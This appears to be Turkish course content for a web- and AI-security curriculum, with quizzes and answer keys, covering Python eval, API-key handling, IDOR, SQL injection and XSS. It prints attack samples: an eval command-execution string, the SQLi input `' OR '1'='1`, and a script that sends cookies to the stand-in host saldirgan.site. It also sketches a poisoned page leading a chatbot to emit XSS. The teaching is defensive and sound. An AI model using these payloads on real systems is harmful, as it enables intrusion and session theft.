RAW.push(String.raw`
# Python: değişken ve karar
=* Bu derste ne çözüyoruz?
Python kodu yukarıdan aşağıya, satır satır çalışır. Bir satır bir değeri isme bağlar, sonraki satır o ismi kullanır, bir başkası duruma göre karar verir. Programların büyük kısmı bu üç hareketten oluşur.
Bu derste küçük kodları okuyup ne yazacaklarını önceden söylemeyi öğreneceksin. Güvenlikte en çok işine yarayacak beceri budur, çünkü açık çoğu zaman uzun kodda değil tek bir yanlış karşılaştırma işaretindedir.
= Neden Python?
AI dünyasının ortak dilidir. Güvenlik araçlarının çoğu da Python'la yazılır. Usta programcı olman gerekmez, ama okuyup küçük betik yazabilmelisin.
= Değişken ve veri türleri
^=^ sağdaki değeri soldaki isme bağlar. Matematikteki eşitlik değildir, atamadır.
| ad = "Deniz"      # str, metin
| yas = 25          # int, tam sayı
| oran = 0.15       # float, ondalık
| aktif = True      # bool, doğru/yanlış
| print(ad)
^print(...)^ parantez içindekini ekrana yazar. Metin tek ya da çift tırnakla yazılır.
Türler önemlidir: ^5 + 5^ sonucu 10, ^"5" + "5"^ sonucu ^"55"^ olur, çünkü metinlerde + yan yana ekler. ^"5" + 5^ ise hata verir. Metni sayıya ^int("5")^ çevirir. ^input()^ kullanıcıdan yazı alır ve her zaman metin döndürür, sayı bekliyorsan çevirmen gerekir.
^print()^, ^int()^, ^input()^ gibi **isim + parantez** gördüğünde hazır bir iş çağrılıyordur. Kendi işlerini yazmayı bir sonraki derste öğreneceksin.
^#^ sonrası açıklamadır, çalışmaz.
K: Ekrana selam yazdıran Python satırını yaz
$ print("selam") || print('selam')
< selam
! print parantez ister, yazı tırnak ister.
? ^"5" + "5"^ sonucu nedir?
+ "55"
- 10
- Hata
! Bunlar yazı, yan yana eklenir. Sayı olsalardı 10 olurdu.
= Karar: if ve karşılaştırma
| if deneme > 5:
|     print("hesap kilitlendi")
| else:
|     print("tekrar dene")
^if^ koşul doğruysa altındaki girintili satırları çalıştırır, değilse ^else^ bölümünü. Girinti (4 boşluk) zorunludur, hangi satırın bloğa ait olduğunu belirler.
Karşılaştırmalar: ^==^ eşit, ^!=^ farklı, ^>^ büyük, ^>=^ büyük ya da eşit. Birleştirmek için ^and^, ^or^, ^not^.
Sınır değerini hep elle dene. ^deneme > 5^ koşulunda 5 için sonuç yanlıştır, yani altıncı denemeye izin verilir. "5 hatada kilitle" isteniyorsa ^>=^ yazılmalıydı. Bu tür hataya **off-by-one** denir.
? ^if deneme > 5^ doğruysa "hesap kilitlendi", değilse "tekrar dene" yazılıyor. deneme = 5 iken ne yazar?
+ tekrar dene
- hesap kilitlendi
- Hiçbir şey
! 5, 5'ten büyük değil. Güvenlik hatalarının çoğu böyle bir kenar değerde saklanır: > mu, >= mi?
M: Kodu anlamıyla eşleştir
x = 5 :: Değeri isme bağla
x == 5 :: Eşit mi?
x != 5 :: Farklı mı?
satır başında # :: Açıklama, çalışmaz
H: Hangi satır hatalı mantık içeriyor? (Sadece yönetici silebilmeli)
. rol = kullanici_rolu()
* if rol != "admin":
.     kayit_sil()
. print("bitti")
! != "admin değilse" demek. Yani yönetici hariç herkes siliyor. Tek karakterlik felaket.
=@ Python'u kur ve ilk dosyanı çalıştır
**Kurmadan denemek için:** colab.research.google.com adresini aç. Google Colab, sayfanın içinde Python çalıştıran ücretsiz bir hizmettir, Google hesabıyla girilir. Kutuya kodu yazıp yanındaki üçgene basarsın.
**Windows'a kurmak için:** python.org/downloads sayfasından ya da Microsoft Store'dan **Python install manager** programını kur. PowerShell'i açıp ^python^ yaz. Bilgisayarda Python yoksa son sürümü kendisi indirir ve ^>>>^ işaretiyle seni bekler. Buraya yazdığın satır hemen çalışır, çıkmak için ^exit()^ yazarsın.
**Dosya çalıştırmak için:** Not Defteri'nde kodu yaz, türü "Tüm dosyalar" seçip bir klasöre ^selam.py^ adıyla kaydet. Tür seçmezsen adı ^selam.py.txt^ olur. Klasörü Dosya Gezgini'nde aç, üstteki adres çubuğuna ^powershell^ yazıp Enter'a bas. PowerShell o klasörde açılır:
| python selam.py
Başkalarının yazıp paylaştığı hazır koda **kütüphane** ya da **paket** denir. ^pip install paketadi^ komutu paketi internetten indirip kurar. Paket kurmak yabancının kodunu almaktır, bunun tuzağını B1'de göreceksin.
K:@ PowerShell'de, bulunduğun klasördeki selam.py dosyasını çalıştıran komutu yaz
$ python selam.py || py selam.py || python .\selam.py || python ./selam.py || python3 selam.py || py .\selam.py
< selam
! Önce programın adı, sonra çalıştıracağı dosya.
=* Aklında kalsın
• ^=^ atar, ^==^ karşılaştırır.
• Tırnak içindeki 5 metindir, tırnaksız 5 sayıdır.
• ^if^ altındaki girintili satırlar yalnız koşul doğruysa çalışır.
• Koşullarda sınır değerini her zaman elle dene: tam 5 olunca ne oluyor?
G: Python'u kur ya da Google Colab aç. Adını soran (^input()^) ve selam veren 3 satırlık programı yazıp çalıştır.

# Python: tekrar ve fonksiyon
=* Bu derste ne çözüyoruz?
Elinde 10.000 satırlık giriş kaydı var ve kaçının hatalı olduğunu bulacaksın. Bir satıra bakmayı anlatan kodu bir kez yazarsın, **döngü** onu 10.000 kez çalıştırır. Aynı işi başka dosyada da yapacaksan koda bir isim verirsin, o da **fonksiyon** olur.
Bu derste ikisini birleştirip gerçekten işe yarayan küçük bir güvenlik programı kuracaksın. Son bölümde de tek satırıyla bütün bilgisayarı teslim edebilen ^eval^ konusuna geleceğiz.
= Liste ve döngü
| denemeler = ["1234", "parola", "qwerty"]
| for d in denemeler:
|     print(d)
^for^, listedeki her eleman için aynı işi yapar. İnsan yorulur, döngü yorulmaz.
=+ Döngüyü adım adım izlemek
| toplam = 0
| for sayi in [3, 5, 2]:
|     toplam = toplam + sayi
| print(toplam)
Tur 1: sayi 3, toplam 3. Tur 2: sayi 5, toplam 8. Tur 3: sayi 2, toplam 10. Liste bitti, döngü biter, 10 yazılır.
^print^ girintinin **dışında** olduğu için bir kez çalışır. İçeride olsaydı her turda, yani 3 kez yazardı.
Başlangıç değeri döngüden önce verilir. İçeride ^toplam = 0^ yazsaydın her turda sıfırlanırdı. Kod okurken bu tabloyu kafanda ya da kağıtta kurmak, hatayı bulmanın en hızlı yoludur.
? ^for d in ["1234", "parola", "qwerty"]: print(d)^ kaç satır yazar?
+ 3
- 1
- Sonsuz
! Her eleman için bir kez.
= Fonksiyon
| def guclu_mu(parola):
|     return len(parola) >= 14
|
| guclu_mu("kedi")   # False
^def^ tanımlar, ^return^ sonucu geri verir, ^len^ uzunluğu sayar.
Fonksiyon, isim verilmiş kod parçasıdır. Parantez içindeki ^parola^ **parametredir**, çağırırken verdiğin değer oraya geçer. ^return^ görünce fonksiyon biter ve değeri çağırana döner.
^return len(parola) >= 14^ satırında önce uzunluk hesaplanır, sonra karşılaştırma yapılır, sonuç True ya da False olarak döner. "kedi" 4 karakter olduğu için False gelir.
K: len("kedi") kaç döner?
$ 4
! Dört harf.
=+ in, len ve dosya okumak
^"HATALI" in satir^ metnin içinde geçiyor mu diye bakar, True ya da False verir. ^len(x)^ metinde karakter, listede eleman sayar.
Dosyayı satır satır okuyan gerçek program:
| def hatali_say(yol):
|     sayac = 0
|     with open(yol, encoding="utf-8") as f:
|         for satir in f:
|             if "HATALI" in satir:
|                 sayac = sayac + 1
|     return sayac
|
| print(hatali_say("giris.log"))
^with^ dosyayı iş bitince kapatır. ^return^ döngünün dışındadır, içeride olsaydı ilk satırdan sonra fonksiyon biterdi.
S: Hatalı girişleri sayan programı sırala
> sayac = 0
> for satir in loglar:
>     if "HATALI" in satir:
>         sayac = sayac + 1
> print(sayac)
= Sözlük (dict)
| kisi = {"ad": "Deniz", "rol": "misafir"}
| kisi["rol"]   # "misafir"
API'lerle konuşurken bunu her gün göreceksin.
M: Eşleştir
["a", "b"] :: Liste
{"ad": "Deniz"} :: Sözlük
def :: Fonksiyon tanımla
return :: Sonucu geri ver
= eval neden tehlikeli?
^eval(metin)^ metni Python ifadesi olarak **çalıştırır**. ^eval("2+3")^ sonucu 5'tir. Ama şu da geçerli bir ifadedir:
| __import__("os").system("whoami")
Bu, işletim sisteminde komut çalıştırır (^whoami^, programın hangi kullanıcıyla çalıştığını yazar, yerine silme komutu da gelebilirdi). Metin kullanıcıdan ya da modelden geliyorsa, programının bütün yetkisiyle istediğini yapabilir. Adı **uzaktan kod çalıştırma (RCE)**, en ağır açık sınıfıdır.
Güvenli yol, metni kod gibi çalıştırmak yerine **ayrıştırmaktır**: sayı için ^int()^ ya da ^float()^, yapılandırılmış veri için ^json.loads()^. Bunlar veri okur, komut çalıştırmaz. Beklenmeyen biçimde hata verirler, sen de isteği reddedersin.
H: En tehlikeli satır hangisi?
. soru = input("İşlem yaz: ")
. cevap = model_sor(soru)
* sonuc = eval(cevap)
. print(sonuc)
! Modelin yazdığı metin kod olarak çalışıyor. Modeli kandıran, makineyi ele geçirir.
?+ ^int(girdi)^ satırına girdi olarak ^__import__("os")^ gelirse ne olur?
+ Hata verir, kod çalışmaz
- os modülü yüklenir ve komut çalışır
- Metin sessizce 0 sayısına çevrilir
! int yalnız sayı biçimini kabul eder. Ayrıştırmanın eval'den farkı bu.
? eval yerine ne yapılmalı?
+ Sadece beklenen biçimi (örneğin sayıları) ayrıştırıp kabul etmek
- Modele "zararlı kod yazma" demek
- eval'i aynen bırakıp hata mesajlarını kullanıcıdan gizlemek
! Rica güvenlik sınırı değildir. Kodla kısıtla.
=* Aklında kalsın
• Döngüyü okurken her turdaki değerleri sırayla yaz.
• Fonksiyon parametre alır, ^return^ ile sonuç döndürür.
• Liste sırayla, sözlük anahtarla erişilir.
• Dışarıdan gelen metni ^eval^ ile çalıştırma. ^int^ ya da ^json.loads^ ile ayrıştır.
G: Bir metin dosyasına 10 satır sahte giriş kaydı yaz, içinde HATALI geçenleri sayan programı çalıştır.

# JSON ve API
=* Bu derste ne çözüyoruz?
Hava durumu uygulaması havayı kendisi ölçmez. Başka bir sunucuya "İzmir kaç derece?" diye sorar ve programın okuyabileceği düzenli bir cevap alır. AI kullanan uygulamalar da modele aynı yolla sorar.
Bu derste bu sorunun ve cevabın biçimini göreceksin. Sonra işin güvenlik kısmı geliyor: istekle birlikte giden **API anahtarı** başkasının eline geçerse, senin adına ve senin paranla istek atabilir.
= API nedir?
**API**, bir programın başka programa hangi istekleri hangi biçimde yollayabileceğini tanımlayan arayüzdür. Web API'lerinde bu, HTTP istekleriyle yapılır.
| curl https://api.ornek.com/v1/hava?sehir=izmir \
|   -H "Authorization: Bearer ANAHTAR"
| → {"sehir": "izmir", "derece": 12}
Adres hangi işlemi istediğini, parametreler ayrıntıyı, ^Authorization^ başlığı kim olduğunu söyler. Cevap çoğunlukla JSON'dur.
API'nin dokümanı izin verilen istekleri anlatır. Güvenlik testinde dokümanda **olmayan** parametreleri ve başka kullanıcılara ait kimlikleri de denersin.
= JSON: ortak yazı biçimi
| {
|   "model": "ornek-model",
|   "mesaj": "Merhaba",
|   "sinir": 100
| }
İsim ve değer çiftleri. Yazılar çift tırnakta, sayılar tırnaksız.
=+ JSON kuralları
JSON'da altı değer türü vardır: metin, sayı, ^true/false^, ^null^, liste ^[ ]^, nesne ^{ }^.
| {"ad": "Deniz", "yas": 25, "aktif": true, "roller": ["okur", "yazar"]}
Anahtarlar ve metinler **çift** tırnakta olur. Tek tırnak geçersizdir. Son elemandan sonra virgül konmaz, yorum yazılmaz.
Python'da ^json.loads(metin)^ metni sözlüğe, ^json.dumps(sozluk)^ sözlüğü metne çevirir. Çevirdikten sonra ^veri["roller"][0]^ sonucu ^"okur"^ olur. Listelerde sayma 0'dan başlar.
Geçerli JSON olması içeriğin **doğru** olduğunu göstermez. ^{"yas": -400}^ da geçerli JSON'dur, değer kontrolü senin işindir.
=~ curl komutunu parça parça okumak
| curl -X POST https://api.ornek.com/v1/mesaj \
|   -H "Authorization: Bearer ANAHTAR" \
|   -H "Content-Type: application/json" \
|   -d '{"mesaj": "Merhaba"}'
^curl^ terminalden HTTP isteği atar. ^-X POST^ metodu, her ^-H^ bir başlığı, ^-d^ gövdeyi verir. Satır sonundaki ^\^ işareti "komut alt satırda devam ediyor" demektir.
^Bearer^ kelimesi "taşıyan" anlamına gelir: bu değeri taşıyan herkes yetkili sayılır. Sunucu kim olduğunu ayrıca sormaz, anahtarın korunması bu yüzden önemlidir.
Test yaparken tarayıcının Network sekmesinde isteğe sağ tıklayıp "Copy as cURL" dersen, aynı isteği terminalde değiştirip tekrar atabilirsin.
H: Bu JSON'da hangi satır bozuk?
. {
.   "ad": "Deniz",
*   rol: 'misafir',
.   "yas": 25
. }
! Anahtar da çift tırnakta olmalı, değerde tek tırnak kullanılamaz.
= API anahtarı nerede durur?
API anahtarı isteğe eklenen gizli metindir. Sağlayıcı kim olduğunu ve faturayı kime yazacağını ona bakarak bilir. Anahtarı bilen, parola ve 2FA olmadan senin hesabınla istek atar.
Kodun içine yazma, **ortam değişkeninden** oku:
| import os
| anahtar = os.environ["API_KEY"]
**Git**, kodun her halini saklayan programdır. Kodun geçmişiyle birlikte durduğu yere **depo (repository)** denir, **GitHub** depoların internette tutulduğu en yaygın sitedir.
Geliştirirken anahtar ^.env^ dosyasında durur, bu dosyanın adı ^.gitignore^ listesine yazılır ki depoya girmesin. Canlı sistemde **sır kasası** kullanılır: sırları şifreli tutan ve kimin okuduğunu kaydeden ayrı bir hizmet (Vault, bulut secret manager).
Tarayıcıya gönderilen JavaScript'e konan anahtar gizli değildir: F12'de Network sekmesinde herkes görür. Bu yüzden tarayıcı senin sunucuna, sunucun AI sağlayıcısına istek atar.
H: Hangi satır güvenlik hatası?
. import os
* anahtar = "sk-ornek-93jf82hf"
. url = "https://api.ornek.com/v1"
. print("başlıyor")
! Anahtar kodun içinde. GitHub'a yüklenince botlar onu çok kısa sürede bulur.
? Anahtarı nereye koymalısın?
+ Ortam değişkenine ya da sır kasasına
- Kodun en altına, görünmesin
- Tarayıcıda çalışan JavaScript'e
! ^os.environ["API_KEY"]^ gibi okursun. Tarayıcıya giden her şeyi kullanıcı görebilir.
=+ Git neden unutmaz?
Git her kaydı (**commit**) saklar. Anahtarı silip yeni commit atarsan son halinde görünmez, ama önceki commit'te aynen durur. ^git log -p^ ile herkes okuyabilir. Depo herkese açıksa botlar yeni commit'leri sürekli tarar, anahtarı dakikalar içinde bulur.
Doğru sıra: **1.** Sağlayıcı panelinden anahtarı iptal et. **2.** Yenisini üret, ortam değişkenine koy. **3.** Kullanım kayıtlarına bak, yabancı istek var mı? **4.** İstersen geçmişi temizle. Geçmişi temizlemek iptalin yerine geçmez, çünkü kopyası alınmış olabilir.
Önlem: ^gitleaks^ gibi araçlar commit'ten önce sır arar.
? Anahtarı yanlışlıkla GitHub'a yükledin, 1 dakika sonra sildin. Şimdi?
+ Anahtarı hemen iptal edip yenisini üretirim
- Sildim, sorun yok
- Depoyu gizliye çevirip aynı anahtarla devam ederim
! Git geçmişi hatırlar, botlar da hızlıdır. Sızan sır yanmıştır.
D: Tarayıcıdan doğrudan AI API'sine gizli anahtarla istek atmak, anahtarı herkese göstermektir.
! İstek kendi sunucundan geçmeli, anahtar orada kalmalı.
S: Güvenli AI çağrısının yolunu sırala
> Kullanıcı mesajı senin sunucuna yollar
> Sunucun kullanıcıyı ve sınırını kontrol eder
> Sunucun gizli anahtarla AI'a sorar
> Cevabı kontrol eder
> Kullanıcıya gösterir
=* Aklında kalsın
• API, programlar arası isteklerin kurallarıdır. JSON, verinin yazılış biçimidir.
• Anahtar koda ve tarayıcıya konmaz, ortam değişkeninde ya da sır kasasında durur.
• Sızan anahtar silinerek değil **iptal edilerek** etkisizleşir.
• Tarayıcı → senin sunucun → AI sağlayıcısı. Anahtar yalnız ortadakinde.
G: Tarayıcıda api.github.com/users/octocat adresini aç. Gördüğün şey gerçek bir JSON cevabı.

# Kimsin ve ne yapabilirsin?
=* Bu derste ne çözüyoruz?
Giriş yaptın, faturanı açtın. Adres çubuğunda ^id=1041^ yazıyor. 1042 yaptın ve komşunun faturası geldi. Parolayı kırmadın, hiçbir şeyi bozmadın, sadece bir sayı değiştirdin.
Sunucu "bu kişi giriş yapmış mı?" diye sordu ama "bu fatura onun mu?" diye sormadı. Bu ders bu iki sorunun farkını anlatıyor. Aynı eksiklik AI botlarında da çok sık görülüyor, son bölümde onu inceleyeceğiz.
= Kimlik doğrulama ve yetkilendirme
**Kimlik doğrulama (authentication, authn):** "Bu istek kimden geliyor?" Parola, 2FA, oturum çerezi bunu cevaplar.
**Yetkilendirme (authorization, authz):** "Bu kişi bu işlemi bu kayıt üzerinde yapabilir mi?" **Her istekte** ve sunucuda kontrol edilir.
İkincisi iki yönde bozulur:
**Yatay yetki aşımı:** aynı seviyedeki başka kullanıcının kaydına erişmek.
**Dikey yetki aşımı:** normal kullanıcının yönetici işlemini yapması.
Yaygın düzen **RBAC**'tır: izinler role, roller kişiye verilir. Ama rol tek başına yetmez. "Müşteri faturayı görebilir" kuralı, **hangi** faturayı sorusunu cevaplamaz.
M: Hangisi hangi soru?
Parola girmek :: Kimlik doğrulama
2FA kodu :: Kimlik doğrulama (ikinci adım)
"Bu faturayı görebilir mi?" :: Yetkilendirme
403 hatası :: Yetki reddi
= IDOR: numarayı değiştir
| /fatura?id=1041   senin faturan
| /fatura?id=1042   komşunun faturası?
Sunucu "giriş yapmış mı?" diye bakıp "**bu fatura onun mu?**" diye bakmazsa, numarayı değiştiren herkesinkini görür. Adı **IDOR** (kırık nesne yetkisi). Hâlâ en sık bulunan açıklardandır.
=+ IDOR nasıl test edilir ve kapatılır?
Test: iki hesap aç. A hesabıyla kendi faturanı iste, isteği Burp'te yakala. Numarayı B hesabının faturasıyla değiştir, A'nın çereziyle gönder. B'nin faturası gelirse açık var. Okumanın yanında değiştirme ve silme isteklerini de dene.
Düzeltme, sahiplik koşulunu sorguya koymaktır:
| fatura = db.bul(no=fatura_no, sahip=kullanici.id)
| if fatura is None:
|     return 404
Tahmin edilemeyen uzun kimlik (**UUID**) kullanmak denemeyi zorlaştırır ama düzeltme değildir. Kimlik bir linkten ya da kayıttan sızabilir, kontrol yine eksik kalır.
H: Açığın sebebi olan satır hangisi?
. kullanici = oturum_kontrol(istek)
. fatura_no = istek["id"]
* fatura = db.bul(fatura_no)
. return fatura
! Faturayı sadece numarayla buluyor. Olması gereken: numara **ve** sahibi = kullanici.
?+ Fatura numaraları UUID yapıldı ama sahiplik kontrolü eklenmedi. Durum?
+ Açık sürüyor, yalnız tahmin etmek zorlaştı
- Açık kapandı, UUID tahmin edilemediği için kontrole gerek yok
- Açık büyüdü, çünkü UUID herkese açık bir listedir
! Linki bilen herkes yine açar. Yetki kontrolü kimliğin uzunluğuna bağlı olmamalı.
? Fatura numarasını değiştiren herkes başkasının faturasını açıyor. Doğru düzeltme hangisi?
+ Sunucuda "bu kayıt bu kullanıcının mı?" kontrolü
- Numarayı sayfada gizlemek
- Fatura numaralarını sayfada yıldızlayarak göstermek
! Tarayıcıdaki gizleme güvenlik değildir, isteği elle atarım.
= AI versiyonu: şaşkın vekil
Destek botunun veritabanında **tüm** müşterilere erişimi var. Kullanıcı bota "1042'nin faturasını göster" diyor. Bot yetkili, kullanıcı değil. Yetkisini başkası adına kötüye kullandırana **şaşkın vekil** (confused deputy) denir.
? Destek botunu nasıl bağlarsın?
+ Sorguları, giriş yapmış kullanıcının yetkisiyle çalıştırırım
- Bota "başkasının faturasını gösterme" yazarım
- Bota yönetici hesabı verip talimatına uzun kurallar yazarım
! Yetki kontrolü modelin dışında, kodda yapılır. Bu cümle seni işe aldırır.
D: Yetki kararı modele bırakılmamalı, kod vermeli.
! Model ikna edilebilir. ^if^ ikna edilemez.
=* Aklında kalsın
• Kimlik doğrulama: kimsin? Yetkilendirme: **bu kaydı** kullanabilir misin?
• Sahiplik kontrolü her istekte, sunucuda ve sorgunun içinde yapılır.
• Numarayı gizlemek ya da uzatmak kontrolün yerini tutmaz.
• AI botu, soran kullanıcının yetkisiyle çalışmalı. Kararı model değil kod verir.
G: PortSwigger Web Security Academy'ye ücretsiz üye ol ve "Access control" bölümünün ilk laboratuvarını çöz. Kendi sitelerin ya da izinli laboratuvar dışında deneme yapma.

# SQL injection
=* Bu derste ne çözüyoruz?
Bir arama kutusu var. Kullanıcı isim yazıyor, program bu ismi bir veritabanı cümlesinin ortasına yapıştırıyor. Kullanıcı isim yerine cümlenin devamını yazarsa ne olur? Veritabanı ikisini ayıramaz ve kullanıcının yazdığını **komut** olarak çalıştırır.
Bu dersi dikkatle oku, çünkü prompt injection da aynı kökten gelir. Burada saldırıyı harf harf izleyeceksin, sonra veriyi komuttan kesin olarak ayıran çözümü göreceksin. AI'da neden bu kadar kesin bir çözüm olmadığı da netleşecek.
= SQL'in temeli
Veritabanı, satır ve sütunlardan oluşan **tablolar** tutar. SQL ile sorgularsın:
| SELECT ad, mail FROM kullanicilar WHERE id = 7
"kullanicilar tablosunda id'si 7 olan satırın ad ve mail sütunlarını getir."
^INSERT^ ekler, ^UPDATE^ değiştirir, ^DELETE^ siler. ^WHERE^ hangi satırlar olduğunu belirler. ^OR^ iki koşuldan biri doğruysa satırı alır.
Metin değerler **tek tırnak** arasına yazılır: ^WHERE ad = 'deniz'^. Veritabanı ilk tırnakta metnin başladığını, ikinci tırnakta bittiğini anlar. ^--^ sonrası yorumdur, çalışmaz. Saldırının tamamı bu tırnak kuralına dayanır.
= Saldırı adım adım
Kod sorguyu metin ekleyerek kuruyor:
| "SELECT * FROM kullanicilar WHERE ad = '" + girdi + "'"
Girdi ^deniz^ ise sorun yok. Girdi ^' OR '1'='1^ ise ortaya çıkan:
| SELECT * FROM kullanicilar WHERE ad = '' OR '1'='1'
Girdideki ilk tırnak, metni **erken kapattı**. Devamındaki ^OR^ artık veri değil, SQL komutunun parçası. ^'1'='1'^ her satır için doğru olduğundan bütün kullanıcılar gelir.
Daha ileri biçimler: ^UNION SELECT^ ile başka tablodan veri eklemek. **Kör (blind)** saldırıda sonuç ekrana gelmez, saldırgan doğru/yanlış sorulara sayfanın verdiği farklı tepkiden veriyi harf harf çıkarır.
? SQL injection'ın kök sebebi ne?
+ Kullanıcı verisinin komutla aynı metne karışması
- Veritabanının yavaş olması
- Veritabanına giriş parolasının kısa ve zayıf olması
! Bunu ezberle: **veri ile talimatın karışması**. Prompt injection aynı hastalığın AI hali.
H: Hangi satır açık yaratıyor?
. ad = istek["ad"]
* sorgu = "SELECT * FROM musteri WHERE ad='" + ad + "'"
. sonuc = db.calistir(sorgu)
. return sonuc
! Veri, komut metnine yapıştırılıyor.
= Çare: parametreli sorgu
| db.calistir("SELECT * FROM musteri WHERE ad = ?", [ad])
Veritabanı önce ^?^ içeren cümleyi **ayrıştırır**, komutun yapısı bu anda kesinleşir. Değer sonra ayrı gönderilir ve yalnızca değer olarak kullanılır. İçinde tırnak ya da OR olması yapıyı değiştiremez, veritabanı adı tam olarak ^' OR '1'='1^ olan birini arar ve bulamaz.
Yasak kelime listesi neden yetmez? ^oR^, ^||^ ya da kodlanmış karakterler listeyi aşar. Üstelik adı "Orhan" olan ya da soyadında tırnak bulunan gerçek kullanıcıyı da engellersin.
İkinci katman: uygulamanın veritabanı kullanıcısına yalnız gereken tablolarda gereken izni ver.
? En doğru savunma hangisi?
+ Parametreli sorgu
- Tırnakları elle silmek
- "OR" kelimesini yasaklamak
! Yasak listeleri aşılır. Yapıyı ayırmak sorunu kökten çözer.
= Kötü haber
SQL'de veri ile komutu ayırmanın kesin yolu var. LLM'lerde **yok**: sistem talimatı da kullanıcı mesajı da web sayfası da aynı metin akışında gider. AI security'nin hâlâ çözülmemiş ana derdi bu.
Y: Prompt injection da parametreli sorgu gibi kesin bir yöntemle tamamen çözülmüştür.
! Bugün bilinen kesin bir çözüm yok. Bu yüzden mimariyle zararı sınırlarız.
=* Aklında kalsın
• Kök sebep: kullanıcı verisi ile komutun aynı metinde birleşmesi.
• Girdideki tırnak, metni erken kapatır ve gerisi komut olur.
• Parametreli sorguda komutun yapısı önce kesinleşir, değer ayrı gider.
• LLM'de böyle kesin bir ayrım yok, bu yüzden zararı yetkiyle sınırlarız.
G: PortSwigger'da "SQL injection" konusunun ilk iki laboratuvarını çöz.

# XSS: sayfaya kod sokmak
=* Bu derste ne çözüyoruz?
Bir forumda yorum yazdın. Yorumun yazı yerine tarayıcının çalıştıracağı kod olsaydı? Site yorumu olduğu gibi sayfaya koyuyorsa, o kod yorumu okuyan **herkesin** tarayıcısında çalışır ve onların hesabıyla işlem yapabilir.
SQL injection'da veri veritabanı komutuna dönüşüyordu. Burada veri sayfa koduna dönüşüyor. Bu derste üç türünü, nasıl engellendiğini ve AI botunun cevabının neden aynı açığa yol açabildiğini göreceksin.
=~ Önce sayfanın kendisi: HTML, JavaScript, DOM
Sunucudan gelen sayfa metindir. Üç dilden oluşur: **HTML** yapıyı, **CSS** görünüşü, **JavaScript** davranışı anlatır.
| <h1>Yorumlar</h1>
| <div id="kutu"></div>
| <script>
|   const kutu = document.querySelector("#kutu")
|   kutu.textContent = "Henüz yorum yok"
| </script>
Tarayıcı HTML'i okuyup bellekte bir ağaç kurar: sayfa → başlık, kutu, betik. Bu ağaca **DOM** denir.
^document.querySelector("#kutu")^, kimliği "kutu" olan parçayı bulur. ^const^ ona isim verir. ^textContent^ içine yazı koyar.
^fetch(adres)^ sayfa yenilenmeden sunucuya istek atar. ^await^ ise cevap gelene kadar beklemek demektir.
Bir JavaScript kodu sayfada çalışıyorsa DOM'un tamamını okuyabilir, değiştirebilir ve kullanıcının oturumuyla istek atabilir. Tarayıcı kodu kimin yazdığına bakmaz, hangi **sayfada** çalıştığına bakar.
= XSS nasıl oluşur?
Tarayıcı sayfayı **HTML** olarak okur. ^<b>^ kalın yazıdır, ^<script>^ içindeki metin ise JavaScript olarak çalışır. JavaScript, sayfada görünen her şeyi okuyabilir ve kullanıcı adına istek gönderebilir.
Site kullanıcı yorumunu sayfaya olduğu gibi koyarsa ve yorum şuysa:
| <script>fetch('https://saldirgan.site/?v='+document.cookie)</script>
yorumu gören herkesin tarayıcısı bu kodu sitenin **kendi kodu** gibi çalıştırır. ^<script>^ şart da değildir:
| <img src=x onerror="...kod...">
Resim yüklenemez, ^onerror^ içindeki kod çalışır. Adı **XSS** (cross-site scripting). Sonuçları: oturum çalma, kullanıcı adına işlem, sahte giriş formu gösterme.
? XSS'te zararlı kod nerede çalışır?
+ Kurbanın tarayıcısında
- Veritabanında
- Saldırganın telefonunda
! SQL injection sunucuyu, XSS diğer kullanıcıları vurur.
=+ Üç XSS türü
**Depolanan (stored):** Zararlı metin veritabanına yazılır: yorum, profil adı, destek talebi. Sayfayı açan herkeste çalışır. En tehlikelisidir, kurbanın linke tıklaması gerekmez.
**Yansıyan (reflected):** Metin istekle gelir ve aynı cevapta geri basılır. Örnek: ^/ara?q=<script>...^ adresinde sayfa "şunu aradınız: ..." diye q'yu basar. Kurbanın hazırlanmış linki açması gerekir.
**DOM tabanlı:** Sunucu masumdur. Sayfanın kendi JavaScript'i, adresten ya da başka kaynaktan aldığı metni ^innerHTML^ gibi tehlikeli bir yere yazar.
M: XSS türünü tanı
Depolanan :: Yoruma yazılır, her okuyanda çalışır
Yansıyan :: Linkin içindedir, tıklayanda çalışır
DOM tabanlı :: Sayfanın kendi JavaScript'i yanlış basar
= Çare: kaçırma ve CSP
Metni sayfaya basmadan önce HTML'de özel anlamı olan karakterleri karşılıklarıyla değiştir:
| <  →  &lt;     >  →  &gt;     "  →  &quot;     &  →  &amp;
Tarayıcı ekranda < gösterir ama etiket olarak okumaz. Buna **output encoding / escape** denir. React gibi kütüphaneler bunu kendiliğinden yapar.
JavaScript'te ^kutu.textContent = metin^ metni yazı olarak koyar. ^kutu.innerHTML = metin^ ise HTML olarak yorumlar, tehlikeli olan budur. Gerçekten HTML gerekiyorsa **DOMPurify** gibi temizleyiciden geçir.
İkinci katman **CSP** başlığıdır:
| Content-Security-Policy: script-src 'self'; img-src 'self'
Yalnız kendi sunucundan gelen kod ve resim yüklenir. Kaçırmada hata yapsan bile satır içi kod çalışmaz.
H: Hangi satır tehlikeli?
. const cevap = await modeleSor(soru)
. const kutu = document.querySelector("#cevap")
* kutu.innerHTML = cevap
. kutu.hidden = false
! innerHTML metni HTML olarak yorumlar. ^textContent^ güvenlidir.
= AI'da neden önemli?
Modelin cevabı da **dışarıdan gelen veridir**. Model zehirli bir sayfa okuyup cevabına ^<img onerror=...>^ koyarsa ve sen bunu innerHTML ile basarsan, XSS'i kendi botun yapmış olur.
? Modelin cevabını ekrana nasıl basarsın?
+ Yazı olarak, ya da HTML gerekiyorsa temizleyiciden geçirerek
- innerHTML ile, bizim botumuz sonuçta
- Modele "asla HTML yazma" deyip gelen cevabı olduğu gibi basarak
! Model çıktısı = güvenilmeyen girdi.
=+ Bağlama göre kaçırma
Aynı metin farklı yerlerde farklı karakterlerle tehlikeli olur:
**HTML gövdesinde** ^<^ etiket başlatır.
**SQL metninde** ^'^ değeri kapatır.
**Komut satırında** ^;^ ve ^|^ yeni komut başlatır.
**Web adresinde** ^&^ yeni parametre açar.
Bu yüzden "girişte bir kere temizledim, artık güvenli" yaklaşımı çalışmaz. Metin, **kullanıldığı yerde** o yerin kuralına göre işlenir: SQL'de parametre, HTML'de kaçırma, komutta argüman listesi. Metnin tehlikeli olduğu bu son noktaya **sink** denir.
D: Aynı metin veritabanında zararsız, tarayıcıda tehlikeli olabilir.
! Tehlike, verinin nerede yorumlandığına bağlıdır. Her varış noktasına uygun kaçış yapılır.
=* Aklında kalsın
• Kod kurbanın tarayıcısında, sitenin kendi koduymuş gibi çalışır.
• Depolanan veritabanından, yansıyan linkten, DOM tabanlı sayfanın kendi kodundan doğar.
• ^textContent^ yazı koyar, ^innerHTML^ HTML olarak yorumlar.
